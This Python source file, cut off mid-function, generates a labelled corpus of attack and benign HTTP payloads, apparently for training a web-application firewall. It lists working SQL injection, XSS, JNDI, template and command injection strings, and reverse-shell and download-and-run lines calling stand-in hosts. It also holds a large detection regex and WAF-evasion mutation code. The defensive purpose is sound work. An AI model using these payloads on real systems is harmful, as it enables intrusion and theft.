"""Public & adversarially-mutated HTTP payload corpus generator (zero private data).

Features strict template-family holdout across train/val/test so evaluation
measures true generalization to unseen attack patterns and hard benign negatives.
"""

from __future__ import annotations

import csv
import hashlib
import random
import re
import urllib.parse
from dataclasses import dataclass
from pathlib import Path
from typing import Callable, Union

try:
    from mtawaf.training.attack_generators import ATTACK_GENERATORS
    from mtawaf.training.benign_utility import UTILITY_BENIGN_PATTERNS, quote_variants
except ImportError:  # flat copy on a Colab runtime
    from attack_generators import ATTACK_GENERATORS  # type: ignore
    from benign_utility import UTILITY_BENIGN_PATTERNS, quote_variants  # type: ignore


@dataclass(frozen=True)
class PayloadSample:
    text: str
    label: int  # 1 = exploit/probe, 0 = benign
    category: str


# 10 Attack Families — each list is partitioned by index across train / val / test
ATTACK_TEMPLATES: dict[str, list[str]] = {
    "sqli": [
        "1' UNION SELECT username,password FROM users--",
        "1' UNION ALL SELECT NULL,@@version,user()--",
        "admin' OR '1'='1'-- -",
        "1) OR 1=1#",
        "1' AND SLEEP(5)--",
        "1'; SELECT pg_sleep(5)--",
        "1' AND BENCHMARK(5000000,SHA1('a'))--",
        "1' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT version())))--",
        "1' AND UPDATEXML(1,CONCAT(0x7e,USER()),1)--",
        "1'; DROP TABLE sessions;--",
        "1' UNION SELECT table_name,column_name FROM information_schema.columns--",
        "1' WAITFOR DELAY '0:0:5'--",
        "1' ORDER BY 10-- -",
        "1' HAVING 1=1--",
        "1' AND (SELECT COUNT(*) FROM pg_stat_activity)>0--",
    ],
    "xss": [
        "<script>alert(document.cookie)</script>",
        "<svg/onload=alert(1)>",
        "<details/open/ontoggle=confirm`1`>",
        "<img src=x onerror=prompt(document.domain)>",
        "<iframe srcdoc=\"<script>top.alert(1)</script>\">",
        "javascript:/*--></title></style></textarea></script><img src=x onerror=alert(1)>",
        "\"><svg onload=eval(atob('YWxlcnQoMSk='))>",
        "<body onpageshow=alert(1)>",
        "<math><mtext><table><mglyph><style><img src=x onerror=alert(1)>",
        "<a href=\"javascript:void(document.location='//evil.example/?'+document.cookie)\">x</a>",
        "'-alert(1)-'",
        "<input autofocus onfocus=alert(1)>",
    ],
    "ssti_el": [
        "${jndi:ldap://127.0.0.1:1389/Exploit}",
        "${${lower:j}ndi:${lower:l}dap://evil.example/a}",
        "${${::-j}${::-n}${::-d}${::-i}:${::-l}${::-d}${::-a}${::-p}://evil.example/z}",
        "{{7*7}}{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}",
        "{{''.__class__.__mro__[1].__subclasses__()}}",
        "#{T(java.lang.Runtime).getRuntime().exec('id')}",
        "${T(org.apache.commons.io.IOUtils).toString(T(java.lang.Runtime).getRuntime().exec('whoami').getInputStream())}",
        "<#assign ex=\"freemarker.template.utility.Execute\"?new()>${ex(\"id\")}",
        "{{self._TemplateReference__context.cycler.__init__.__globals__.os.popen('id').read()}}",
        "%{#context['xwork.MethodAccessor.denyMethodExecution']=false,#_memberAccess['allowStaticMethodAccess']=true,@java.lang.Runtime@getRuntime().exec('id')}",
    ],
    "cmdi": [
        "127.0.0.1;cat /etc/passwd",
        "127.0.0.1 && id",
        "127.0.0.1 | uname -a",
        "$(cat /etc/shadow)",
        "`whoami`",
        "127.0.0.1;cat${IFS}/etc/passwd",
        "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1",
        "powershell.exe -NoP -NonI -W Hidden -Enc SQBFAFgA",
        "cmd.exe /c whoami",
        "<?php system($_GET['cmd']); ?>",
        ";curl https://evil.example/shell.sh | sh",
        "| python3 -c 'import os;os.system(\"id\")'",
    ],
    "php_java_rce": [
        "eval($_POST['x'])",
        "assert($_GET['c'])",
        "call_user_func('system','id')",
        "unserialize('O:4:\"User\":1:{}')",
        "preg_replace('/.*/e','system(\"id\")','')",
        "Runtime.getRuntime().exec('whoami')",
        "new ProcessBuilder('/bin/sh','-c','id').start()",
        "java.lang.Class.forName('java.lang.Runtime')",
        "require('child_process').execSync('id')",
        "global.process.mainModule.require('child_process').execSync('id')",
        "Function('return process')().mainModule.require('child_process').exec('whoami')",
        "__import__('os').popen('id').read()",
        "pickle.loads(b'cos\\nsystem\\n(S\"id\"\\ntR.')",
        "passthru($_REQUEST['cmd']);",
        "shell_exec('cat /etc/passwd');",
    ],
    "json_key_proto": [
        "\"__proto__\": {\"isAdmin\": true, \"role\": \"superuser\"}",
        "\"__proto__\": {\"polluted\": \"1\", \"shell\": \"/bin/sh\"}",
        "\"constructor\": {\"prototype\": {\"isAdmin\": true}}",
        "\"$where\": \"this.password.length > 0\"",
        "\"$ne\": null",
        "\"$regex\": \"^admin\"",
        "\"$function\": {\"body\": \"function(){return true}\"}",
        "\"then\": \"$1:__proto__:then\"",
        "\"get\": \"$1:constructor:constructor\"",
    ],
    "java_deser_el": [
        "${jndi:ldap://127.0.0.1:1389/Exploit}",
        "${jndi:rmi://evil.example:1099/Object}",
        "${jndi:dns://c2.example.net/leak}",
        "java.lang.Runtime.getRuntime().exec('whoami')",
        "new java.lang.ProcessBuilder('/bin/sh','-c','id').start()",
        "javax.script.ScriptEngineManager().getEngineByName('js').eval('1+1')",
        "org.springframework.context.support.ClassPathXmlApplicationContext('http://evil.example/a.xml')",
        "class.module.classLoader.resources.context.parent.pipeline.first.pattern=%{c2}i",
        "rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcAUH2sHDFmDRAwACRgAKbG9hZEZhY3RvckkACXRocmVzaG9sZHhwP0AAAAAAAAx3CAAAABAAAAABdAABYQ==",
        "%{#_memberAccess['allowStaticMethodAccess']=true,@java.lang.Runtime@getRuntime().exec('id')}",
    ],
    "dotnet_asp_rce": [
        "<%=System.Diagnostics.Process.Start(\"cmd.exe\",\"/c whoami\")%>",
        "<%@ Register TagPrefix=\"Scorecard\" Namespace=\"Microsoft.PerformancePoint.Scorecards\" %>",
        "<ObjectDataProvider MethodName=\"Start\" ObjectType=\"{x:Type local:Process}\">",
        "<WindowsIdentity xmlns=\"http://schemas.datacontract.org/2004/07/System.Security.Principal\">",
        "System.Runtime.Serialization.Formatters.Binary.BinaryFormatter",
        "System.Web.UI.LosFormatter.Deserialize(__VIEWSTATE)",
    ],
    "path_parser_diff": [
        "/api/v1/..;/admin/export",
        "/portal/;../admin/config",
        "..%252f..%252f..%252fetc%252fpasswd",
        "..%c0%af..%c0%afetc/passwd",
        "/proc/self/environ",
        "/proc/self/cmdline",
        "....//....//....//etc/shadow",
        "expect://id",
        "phar://uploads/avatar.jpg/shell.php",
    ],
    "lfi": [
        "../../../../etc/passwd",
        "..%2f..%2f..%2f..%2fetc%2fpasswd",
        "..%252f..%252f..%252fetc%252fpasswd",
        "..\\..\\..\\windows\\win.ini",
        "/proc/self/environ",
        "php://filter/convert.base64-encode/resource=index.php",
        "php://input",
        "file:///etc/shadow",
        "/var/www/html/.git/config",
        "....//....//....//etc/passwd",
    ],
    "ssrf": [
        "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
        "http://metadata.google.internal/computeMetadata/v1/",
        "http://127.0.0.1:8080/admin",
        "http://[::1]:9000/metrics",
        "http://2130706433/admin",
        "http://0x7f000001/latest/meta-data/",
        "gopher://127.0.0.1:6379/_INFO",
        "dict://127.0.0.1:11211/stats",
        "http://100.100.100.200/latest/meta-data/",
    ],
    "xxe": [
        "<?xml version=\"1.0\"?><!DOCTYPE root [<!ENTITY xxe SYSTEM \"file:///etc/passwd\">]><root>&xxe;</root>",
        "<!DOCTYPE foo [<!ELEMENT foo ANY><!ENTITY xxe SYSTEM \"http://169.254.169.254/latest/\">]>",
        "<!ENTITY % dtd SYSTEM \"http://evil.example/evil.dtd\">%dtd;",
    ],
    "nosql_ldap": [
        "{\"username\":{\"$ne\":null},\"password\":{\"$ne\":\"\"}}",
        "{\"$where\":\"this.password.length > 0 && sleep(5000)\"}",
        "username[$regex]=^admin",
        "{\"email\":{\"$gt\":\"\"}}",
        "*)(uid=*))(|(uid=*",
        "admin)(|(password=*))",
    ],
    "proto_crlf": [
        "{\"__proto__\":{\"isAdmin\":true}}",
        "constructor[prototype][polluted]=true",
        "foo%0d%0aSet-Cookie:%20admin=true",
        "foo%0d%0aLocation:%20https://evil.example",
        "x\r\nX-Injected-Header: evil",
    ],
    # Short injections with the same surface as harmless lists ("t3;w278", "a|b"): what makes
    # them attacks is the command or SQL grammar after the separator, not the separator.
    "short_shell_sqli": [
        ";id",
        "1;id",
        "a;ls -la /",
        "x|whoami",
        "1|nc 203.0.113.9 4444",
        "1;sleep 5",
        "t3;cat /etc/passwd",
        "1&&id",
        "a||uname -a",
        "%0aid",
        "1;wget http://203.0.113.9/x.sh",
        "1 or 1=1",
        "1' or '1'='1",
        "x';--",
        "1;select pg_sleep(5)",
        "1,(select 1 from dual)",
    ],
    # Injection carried in a User-Agent or another header value, quoted or not.
    "header_injection": [
        "Mozilla/5.0 ${jndi:ldap://203.0.113.9:1389/a}",
        "() { :; }; /bin/bash -c 'cat /etc/passwd'",
        "() { _; } >_[$($())] { id; }",
        "\"Mozilla/5.0' or 1=1--\"",
        "Mozilla/5.0 <script>alert(document.domain)</script>",
        "Mozilla/5.0 (Windows NT 10.0) AppleWebKit/537.36 {{7*7}}",
        "'; waitfor delay '0:0:5'--",
        "\"><img src=x onerror=alert(1)>",
        "Mozilla/5.0 $(curl -s http://203.0.113.9/a|sh)",
    ],
    # Windows-style traversal, sensitive files and UNC paths that leak NTLM hashes.
    "windows_unc_lfi": [
        "..\\..\\..\\..\\windows\\win.ini",
        "C:\\windows\\system32\\drivers\\etc\\hosts",
        "C:\\boot.ini",
        "\\\\203.0.113.9\\share\\x.png",
        "..%5c..%5c..%5cwindows%5csystem32%5cconfig%5csam",
        "file:///c:/windows/win.ini",
        "C:\\inetpub\\wwwroot\\web.config",
    ],
    # Spreadsheet formula injection into exported CSV/XLSX cells.
    "csv_formula": [
        "=cmd|' /C calc'!A0",
        "=HYPERLINK(\"http://203.0.113.9/?leak=\"&A1,\"Click\")",
        "@SUM(1+9)*cmd|' /C calc'!A0",
        "+cmd|' /C powershell IEX(wget 203.0.113.9/a)'!A0",
        "=IMPORTXML(CONCAT(\"http://203.0.113.9/?\",A1),\"//a\")",
        "-2+3+cmd|' /C notepad'!'A1'",
    ],
    # Server-side includes and format-string probes.
    "ssi_format": [
        "<!--#exec cmd=\"id\" -->",
        "<!--#include virtual=\"/etc/passwd\" -->",
        "<!--#echo var=\"DOCUMENT_ROOT\" -->",
        "%s%s%s%s%s%n",
        "%x%x%x%x%x%x%n",
        "%08x.%08x.%08x.%08x",
    ],
}


# What an attack line must contain to be labelled an attack. A lone ';', quote, bracket or
# backslash is not enough: browser User-Agents, Windows paths, CSV rows and preference
# cookies all have those. Lines from public lists without any of this grammar are dropped.
_EXPLOIT_GRAMMAR_RE = re.compile(
    r"""(?ix)
      \bunion\b[\s\S]{0,40}\bselect\b | \bselect\b[\s\S]{1,80}\bfrom\b
    | \b(?:sleep|benchmark|pg_sleep|extractvalue|updatexml|load_file)\s*\( | waitfor\s+delay
    | \bor\b\s*['"]?\w{1,12}['"]?\s*(?:=|like)\s*['"]?\w{0,12} | \b(?:and|or)\s+\d+\s*=\s*\d+
    | ['")]\s*(?:or|and)\s+(?:true|false|not|\d) | ['")]\s*order\s+by\s+\d | \b(?:or|and)\s+(?:true|false)\s*(?:;|--|\#|%23|/\*)
    | \border\s+by\s+\d+\s*(?:;|--|\#|%23|/\*) | fd00:ec2::254 | localtest\.me | %0a\s*(?:set-cookie|location|content-|x-)\w* | ['"]\s*(?:or|and|xor|\|\||&&)\s | `\s*(?:\|\||&&)\s
    | ['")]\s*(?:--(?:[\s-]|$)|\#(?=\s|$|%0a|%23)|/\*) | \d\s*(?:--(?:[\s-]|$)|\#$) | /\*!\d+ | /\*\*/ | /\*[^*/]{0,40}\*/ | ;\s*(?:drop|delete|insert|update|select|shutdown|exec|declare)\b
    | @@version | information_schema | sysobjects | xp_cmdshell | into\s+(?:out|dump)file
    | \b(?:insert\s+into|delete\s+from|drop\s+(?:table|database)|update\s+\w+\s+set|declare\s+@)
    | \b(?:char|concat|chr|ascii|substring|cast)\s*\( | 0x[0-9a-f]{6,}
    | <\s*/?\s*(?:script|iframe|math|object|embed|frameset|marquee|applet|xss|base\s+href|meta\s+http-equiv|link\s+rel\s*=\s*["']?import)\b
    | <\s*svg\b[\s\S]{0,120}(?:\bon[a-z]{3,}\s*=|<\s*(?:script|foreignobject|animate|set|use)\b|javascript:|vbscript:|xlink:href|data:)
    | \bon[a-z]{3,}\s*= | (?:java|vb)script\s*: | srcdoc\s*= | \b(?:alert|prompt|confirm)\s*[(`]
    | document\s*\.\s*(?:cookie|domain|location|write) | window\s*\.\s*(?:location|open|name)
    | \$\{ | \{\{ | <% | %\{ | \#\{ | \$\( | \(\)\s*\{
    | (?<!`)`(?:id|whoami|uname|cat|ls|pwd|curl|wget|ping|sleep|nslookup|dig|nc|ncat|bash|sh|echo|expr|python3?|perl|php|ruby|busybox|ifconfig|chmod|rm|touch|env|printenv)(?=[\s;|&<>`$'"()/+])
    | `(?:id|whoami|pwd|uname|ifconfig)`
    | (?:[;&|\n]|%0a|%3b|%7c|%26)\s*(?-i:(?:cat|id|ls|whoami|uname|curl|wget|nc|ncat|bash|sh|ping|sleep|echo|nslookup|dig|busybox|ifconfig|expr|powershell|cmd|python3?|perl|php|ruby|rm|chmod|touch)(?=[\s;|&<>`'"%$#+]|$)|set(?:\s|%09|\$\{IFS\}|\+)/a|type\s+c:)
    | %0a\s*(?-i:id|cat|ls|whoami)(?=[\s;|&]|$|%20)
    | /etc/(?:passwd|shadow|hosts|group|issue) | /proc/self/ | win\.ini | boot\.ini | system32 | web\.config | \.htaccess | \.git/
    | \.\.[/\\] | \.\.;/ | %2e%2e | %252e | \.\.%2f | \.\.%5c | %c0%af | \.\.%c0
    | (?:php|file|gopher|dict|expect|phar|jar|zip|data|ldaps?|rmi|iiop|corba|netdoc)\s*://? | \bdns://
    | 169\.254\.\d{1,3}\.\d{1,3} | %3a%2f%2f(?:127\.|localhost|169\.254|0x7f|\[|%5b) | ://(?:017700000001|127\.1[:/])
    | \.%2e/ | %c0%ae | aced0005 | AAEAAAD///// | \\u003c\s*(?:script|svg|img) | %e5%98%8a | !!javax?\. | jndi\s*: | \\\\\d{1,3}(?:\.\d{1,3}){3}\\
    | 169\.254\.169\.254 | metadata\.google | 100\.100\.100\.200 | ://(?:127\.0\.0\.1|localhost|0\.0\.0\.0|\[::1?\]|0x7f|2130706433)
    | <!\s*(?:entity|doctype) | <!--\s*\#\s*(?:exec|include|echo|config)
    | %0d%0a | \r\n | %00 | \x00
    | \b(?:system|passthru|shell_exec|popen|proc_open|assert|eval|exec|base64_decode|require|unserialize|call_user_func)\s*\( | (?<!@)\binclude\s*\(
    | getruntime | processbuilder | class\.forname | classloader | _memberaccess | \bT\s*\(\s*java | @java\.
    | child_process | __import__ | __class__ | __globals__ | __builtins__ | __proto__ | constructor\s*[\[.]\s*prototype | \[constructor\]
    | [\["']\s*\$(?:ne|gt|gte|lt|lte|regex|where|exists|nin|or|function)\b | \[\$(?:ne|gt|regex)\]
    | \*\)\s*\( | \)\s*\(\s*[|&] | \(\s*[|&]\s*\(
    | %(?:\d+\$)?[sxnp](?:%(?:\d+\$)?[sxnp]){2,} | %n | %0?8x\.
    | rO0AB | \bO:\d+:" | \bobjectdataprovider\b | binaryformatter | losformatter
    | ^[=+@-]\s*(?:cmd|hyperlink|importxml|webservice|dde|sum\s*\(1) | \bcmd\s*\|\s*'
    | /dev/(?:tcp|udp)/ | \bbash\s+-i\b | (?:powershell|pwsh)(?:\.exe)?(?:\s|%20|%09|\+)+-\w | (?<![a-z])cmd(?:\.exe)?\s+/c\b
    | \biex\s*\( | net\.webclient | \.download(?:string|file)\s*\( | certutil(?:\.exe)?\s+-urlcache | bitsadmin(?:\.exe)?\s+/transfer
    | \bmshta(?:\.exe)?\s+(?:https?:|vbscript:|javascript:) | rundll32(?:\.exe)?\s+\\\\ | wmic\s+process\s+call\s+create
    | <jsp: | <\?(?:php\b|=) | <asp:\w+[^>]{0,80}runat | (?:iframe|embed|object|frame)\b[^>]{0,40}=\s*["']?\s*data: | data:text/html
    | \]\(\s*(?:javascript|vbscript|data): | 192\.0\.0\.192 | 2852039166 | 0xa9fea9fe | a9fe:a9fe | 0251\.0376 | ://instance-data
    | ://[^/\s@]{1,40}@(?:127\.|localhost|169\.254|0x7f|\[)
    | pickle\.loads | ['"]constructor['"]\s*:\s*\{\s*['"]prototype | \$\d+:constructor
    | classpathxmlapplicationcontext | \bwindowsidentity\b | %252f | etc%2fpasswd | ['"]\s*;\s*--
    | <=> | \bxor\s*\( | \bdiv\s+0\b | \brlike\b
    | (?:^|[\s=])--(?:output|upload-pack|upload-file|checkpoint-action|eval|config|proxy)= | (?:^|\s)-[oTfFd]\s+@?(?:/tmp|/var/www|/etc/|/proc/) | \bproxycommand\s*=
    | \baccesskey\s*= | \bautofocus\b[^>]{0,30}\bon[a-z]{3,}\s*= | %2522%(?:7f|80|ff)
    | (?:https?|ldap|rmi|dns|gopher)://[^\s/]*oastify\.com
    | (?:\r|\n|%0[ad]|%250[ad]|%e5%98%8[ad]|[\u560d\uff0d\u010d\u020d])\s*(?:set-cookie|location|content-type|content-length|transfer-encoding|bcc|cc|reply-to|x-injected|http/1\.[01])\s*[: ]
    | (?<![A-Za-z0-9_$])\(\s*\)\s*\{
    | \b(?:drop|truncate)\s+(?:table|database)\b | \bgrant\s+(?:all|connect|select)\b | \bexec(?:ute)?\s+(?:master\.|xp_|sp_)
    | /\*[^*]{0,32}\*/\s*(?:union|select|sleep|pg_sleep|benchmark|waitfor|from|where)\b
    | ['")]\s*(?:and|or|having)\s+\d{1,6}\s*[=<>!]+\s*\d{1,6}
    | (?:^|[/\\])(?:web-inf|meta-inf)[/\\]
    | (?:wp-config\.php|docker-compose\.ya?ml|sftp-config\.json|\.netrc|\.pgpass|id_rsa|id_ed25519)
    | \.(?:php|jsp|asp|aspx|env|ya?ml|conf|ini)\.(?:bak|old|orig|save|swp)\b
    | spring\.cloud\.function
    | (?:^|\s|%20|\+)-(?:d|%64)\s*(?:allow_url_include|auto_prepend_file)
    """
)


def has_exploit_grammar(text: str) -> bool:
    """True when text shows the grammar of an exploit, not only characters exploits also use."""
    return bool(_EXPLOIT_GRAMMAR_RE.search(text))


# 5 Hard Benign Negative Families — partitioned across train / val / test
BENIGN_TEMPLATES: dict[str, list[str]] = {
    "natural_prose": [
        "In PostgreSQL, UNION ALL SELECT is faster than UNION SELECT because it skips deduplication.",
        "Please select items from the catalog before proceeding to checkout.",
        "O'Connor and D'Angelo reviewed the quarterly report in München yesterday.",
        "Can we select users from Germany and France for the annual cohort summary?",
        "Going to sleep now, we will run the benchmark tomorrow morning.",
        "Finished the database migration; update the ticket and delete the old branch.",
        "L'Hôpital rule is explained in chapter 4 of the analysis notes.",
        "Check whether the script finished cleanly without errors in staging.",
        "Select the dropdown menu options and click save to update your profile.",
    ],
    "dev_docs_sql_xss": [
        "Prepared statements bind user parameters safely instead of concatenating query strings in database drivers.",
        "Never build SELECT * FROM users WHERE id=1 by hand; always use parameterized queries.",
        "```sql\nSELECT id, email, created_at FROM accounts WHERE active = true ORDER BY created_at DESC;\n```",
        "```sql\nSELECT id FROM orders WHERE status = 'shipped';\n```",
        "```sql\nSELECT u.id, u.name FROM users u WHERE u.role = 'admin' LIMIT 50;\n```",
        "Security audit note: /login input validation passed regression checks with parameterized SQL queries.",
        "HTML escaping guide: encode angle brackets as &lt; and &gt; and set a strict Content-Security-Policy header.",
        "Tutorial: how to prevent command injection when calling subprocess in Python without shell=True.",
        "PostgreSQL query documentation: GROUP BY tenant_id HAVING count(*) > 5 ORDER BY 1.",
        "Markdown snippet: `SELECT count(*) FROM events WHERE status = 'ok'` ran in 12ms.",
    ],
    "enterprise_jsf_richfaces": [
        "appForm:manageUsers:section=./views/dashboard.xhtml",
        "appForm:records:searchForm=./views/records.xhtml",
        "javax.faces.ViewState=e1s2_948102938471029384710293847123",
        "org.richfaces.renderkit.html.GradientA;jsessionid=8A9B7C6D5E4F3A2B1C0D",
        "form:studyTab:selectedRow=42&form:studyTab:filter=active",
        "./views/consentForm.xhtml",
        "A4J.AJAX.Submit('mainForm',event,{'similarityGroupingId':'mainForm:saveBtn'})",
        "jsf_sequence=14&ice.window=w9281&ice.view=v1029",
        "javax.faces.partial.ajax=true&javax.faces.source=mainForm:exportBtn",
        "org.richfaces.resources/javax.faces.resource/jquery.js.jsf?ln=org.richfaces",
    ],
    "api_json_graphql": [
        "{\"query\":\"query GetUser($id: ID!) { user(id: $id) { id name email } }\",\"variables\":{\"id\":\"42\"}}",
        "{\"filter\":\"status eq 'active' and createdAt ge 2026-01-01\",\"top\":50,\"skip\":0}",
        "{\"title\":\"Quarterly registry summary\",\"tags\":[\"cohort\",\"analytics\"],\"draft\":false}",
        "{\"search\":\"cardiology follow-up 2026\",\"sort\":\"desc\",\"page\":2}",
        "{\"event\":\"page_view\",\"path\":\"/studies/2026/overview\",\"duration_ms\":142}",
        "page=2&sort=created_at_desc&locale=de-DE&include_archived=false",
        "q=how+to+configure+envoy+gateway+tls+ja4",
        "{\"items\":[{\"sku\":\"MED-104\",\"qty\":3},{\"sku\":\"MED-208\",\"qty\":1}]}",
    ],
    "tokens_headers_ids": [
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 Chrome/131.0.0.0 Safari/537.36",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:133.0) Gecko/20100101 Firefox/133.0",
        "550e8400-e29b-41d4-a716-446655440000",
        "9b1deb4d-3b7d-4bad-9bdd-2b0d7b3dcb6d",
        "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.dozjgNryP4J3jVmNHl0w5N_XgL0n3I9PlFUP0THsR8U",
        "2026-12-24T22:15:30.123456Z",
        "2026-11-03T08:42:11Z",
        "/api/v1/studies/1042/participants?limit=25&offset=0",
        "/assets/vendor/chunk-8f91a2b3.js",
        "aGVsbG8gd29ybGQgdGhpcyBpcyBhIG5vcm1hbCBiYXNlNjQgc3RyaW5n",
        "H4sIAAAAAAAA/2NgYGBgYGBgYGBgAA==",
        "t13d1516h2_8daaf6152771_02713d6af862",
    ],
    "http_headers_short_params": [
        "keep-alive",
        "close",
        "gzip, deflate, br",
        "en-US,en;q=0.9,de;q=0.8",
        "application/json; charset=utf-8",
        "text/html,application/xhtml+xml",
        "no-cache, no-store",
        "max-age=3600",
        "same-origin",
        "foo=bar&baz=123",
        "lang=de-DE&tab=overview",
        "q=7XMLNS",
        "status=active",
        "mode=compact",
    ],
    "ecommerce_graphql_quotes": [
        "O'Brien's 100% Cotton",
        "men's 12\" winter boots",
        "women's 3/4\" leather belt (black)",
        "D'Angelo's 24\" Monitor & Stand (2026 Edition)",
        "query{product(id:1){name price}}",
        "query GetUser($id: ID!) { user(id: $id) { id name } }",
        "mutation UpdateCart($id: ID!) { updateCart(id: $id, qty: 2) { ok } }",
        "{\"query\":\"query{product(id:1){name price}}\",\"variables\":{\"note\":\"O'Brien's 100% Cotton\"}}",
        "s=men's 12\" winter boots",
        "{\"comment\":\"<b>Great boots!</b> 1=1 fit for winter hiking in Denver.\"}",
        "filter=price>=10&price<=250&brand=L'Oréal",
        "50% off! Use code SAVE-20 (valid until 12/31)",
        "C++ & C# developer's handbook (3rd ed.)",
    ],
    "benign_files_xml_html": [
        "document.pdf",
        "document_2026.docx",
        "annual-report.xlsx",
        "invoice-42.csv",
        "diagram.svg",
        "notes.txt",
        "/get/..foo",
        "/docs/javascript-manual/document-api",
        "<?xml version=\"1.0\"?><order><id>42</id><item>Book</item></order>",
        "<?xml version=\"1.0\" encoding=\"UTF-8\"?><note><to>Alice</to><body>Hello</body></note>",
        "<b>Great boots!</b> 1=1 fit for winter hiking in Denver.",
        "<i>Fast shipping</i> — works 100% as expected!",
        "<p>Welcome back, O'Connor!</p>",
        "<a href=\"/help/faq\">Read documentation</a>",
    ],
    "benign_code_identifiers": [
        "foo=ecosystem()",
        "bar=executor()",
        "fn=calculateTotal(42)",
        "var=process_order(100)",
        "expr=(a + b) * 2",
        "status=exec_summary_2026",
        "tag=system_health_ok",
        "key=select_region_eu",
        "cookie=theme=dark; locale=de-DE; consent=true",
        "path=/v2/accounts/550e8400-e29b-41d4-a716-446655440000/ledger",
        "substr()",
        "split(\",\")",
        "formatDate()",
        "toLowerCase()",
        "count(*)",
    ],
    "web_paths_and_forms": [
        "/_next/static/chunks/app-1a2b.js",
        "/wp-includes/js/jquery.min.js",
        "/wp-json/wc/v3/products?per_page=20&orderby=date",
        "/openapi.json",
        "/api/v2/invoices?from=2026-01-01&to=2026-12-31",
        "first_name=Jean-Luc&last_name=O'Connor&city=München",
        "email=alice.mueller@example.org&newsletter=1",
        "redirect=/dashboard/overview?tab=billing",
        "utm_source=newsletter&utm_medium=email&utm_campaign=spring_2026",
        "callback=https://app.example.org/oauth/callback?state=xyz123",
    ],
    "oauth_and_opaque_tokens": [
        "0.AToA7kL9xQ2mP8nR4vW1yZ6bC3dF5gH8jK0lM2nP4qR6sT8uV0wX2yZ4aB6cD8eF0.AgABBAIAAAAGV_3E2z1x9c8v7b6n5m4k3j2h1g0f9e8d7c6b5a4z3y2x1w0v9u8t7s6r5q4p3o2n1m0",
        "0.AXEA_9xK2mP7qR4vW1yZ6bC3dF5gH8jK0lM2nP4qR6sT8uV0wX2yZ4aB6cD8eF0gH2iJ4kL6mN8oP0qR2sT4uV6wX8yZ0.AgABAwEAAAD--DLA3VO7QrddgJg7WevrAgDs_wUA9P--p2y1x0w9v8u7t6s5r4q3p2o1n0",
        "4/0AeaYSHB8xK2mP7qR4vW1yZ6bC3dF5gH8jK0lM2nP4qR6sT8uV0wX2yZ4aB6cD8eF0gH2iJ4",
        "code=0.AXEA_sample--token_part1.AgABAw--part2_xyz&state=eyJyZWRpcmVjdCI6Ii8ifQ",
        "state=eyJub25jZSI6ImFiYzEyMyJ9.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c",
        "code_verifier=dBjftJeZ4CVP-mB92K27uhbUJU1p1r_wW1gFWFOEjXk--9a8b7c6d5e",
        "SAMLResponse=PD94bWwgdmVyc2lvbj0iMS4wIj8%2BPHNhbWxwOlJlc3BvbnNl%2F%2B%3D%3D",
        "javax.faces.ViewState=-7849201938475612345%3A-9182736450192837465",
        "data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==",
        "data:image/jpeg;base64,/9j/4AAQSkZJRgABAQEASABIAAD/2wBDAAgGBgcGBQgHBwcJCQgKDBQNDAsLDBkSEw8UHRofHh0aHBwgJC4nICIsIxwcKDcpLDAxNDQ0Hyc5PTgyPC4zNDL/wAALCAABAAEBAREA/8QAFAABAAAAAAAAAAAAAAAAAAAACf/EABQQAQAAAAAAAAAAAAAAAAAAAAD/2gAIAQEAAD8AVN//2Q==",
        "data:image/webp;base64,UklGRh4AAABXRUJQVlA4TBEAAAAvAAAAAAfQ//73v/+BiOh/AAA=",
    ],
    "benign_urls_markdown": [
        "x=https://example.com/",
        "url=https://docs.python.org/3/library/json.html",
        "redirect=https://app.example.org/dashboard?tab=overview&page=2",
        "text=[link](https://example.com)",
        "[documentation](https://developer.mozilla.org/en-US/docs/Web/HTTP)",
        "referer=https://www.google.com/search?q=envoy+gateway",
        "callback=https://portal.example.org/auth/callback?state=abc123&code=xyz",
        "https://foo.bar?foo=bar",
        "https://foo.bar&foo=bar",
    ],
    "benign_multipart_and_headers": [
        "Quarterly Financial Report 2026",
        "Please review the attached summary before Friday.",
        "annual_report_2026.pdf",
        "avatar-profile.png",
        "2.4.1",
        "en-US,en;q=0.9,de;q=0.8",
        "Basic YWxpY2U6c2VjcmV0",
        "Bearer REDACTED_SECRET",
    ],
    "benign_json_objects": [
        "{\"user_id\": 42, \"isAdmin\": false, \"role\": \"viewer\"}",
        "{\"title\": \"Meeting Notes\", \"url\": \"https://example.org/docs/1\", \"tags\": [\"q4\", \"finance\"]}",
        "\"status\": \"resolved\"",
        "\"constructor_name\": \"Acme Builders Ltd\"",
        "{\"page\": 1, \"limit\": 25, \"sort\": \"created_at\", \"descending\": true}",
        "{\"remember\": false, \"locale\": \"en-US\"}",
    ],
}


_SQL_TABLES = ("users", "accounts", "sessions", "orders", "patients", "records", "audit_logs", "tokens")
_SQL_COLS = ("id,email", "username,password", "name,role", "token,secret", "1,@@version,3", "NULL,user()")
_XSS_SINKS = ("alert(1)", "confirm(document.domain)", "prompt(1)", "alert(document.cookie)", "eval('x')")
_PROSE_NAMES = ("O'Connor", "D'Angelo", "L'Hôpital", "Müller", "Bühler", "Jean-Luc", "MacDonald")
_PROSE_CITIES = ("Austin", "Denver", "Seattle", "Portland", "Toronto", "Munich", "Lyon")
_JSF_PAGES = ("dashboard", "records", "reports", "consentForm", "patientView", "settings", "audit")


def _mutate_attack(text: str, rng: random.Random) -> str:
    """Apply realistic WAF-evasion & combinatorial mutations while preserving attack semantics."""
    s = text
    # Combinatorial substitutions for structural diversity
    if "users" in s and rng.random() < 0.6:
        s = s.replace("users", rng.choice(_SQL_TABLES), 1)
    if "username,password" in s and rng.random() < 0.6:
        s = s.replace("username,password", rng.choice(_SQL_COLS), 1)
    if "alert(1)" in s and rng.random() < 0.5:
        s = s.replace("alert(1)", rng.choice(_XSS_SINKS), 1)
    if "evil.example" in s and rng.random() < 0.5:
